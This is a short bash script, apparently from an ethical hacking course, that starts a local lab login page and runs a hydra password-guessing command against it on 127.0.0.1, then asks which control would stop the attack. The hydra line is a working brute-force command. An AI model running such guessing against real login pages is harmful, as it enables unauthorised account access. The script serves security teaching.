#!/usr/bin/env bash
# Online guessing against the local login page
# Tool: hydra | Chapter: 22
# Author: Dena Abu Laila - github.com/denaabulaila
# Ethical Hacking Diploma
# For authorised training only.
# shellcheck source=../lib/common.sh
. "$(dirname "${BASH_SOURCE[0]}")/../lib/common.sh"
banner 22 "Online guessing against the local login page"

need hydra
start_site
show hydra -l student -P "$LABS/small.txt" -t 4 -f -s 8080 127.0.0.1 http-post-form "/login:username=^USER^&password=^PASS^:Login failed"
note "This script works on 127.0.0.1 only. Which control would stop it: a lockout, a rate limit or MFA?"
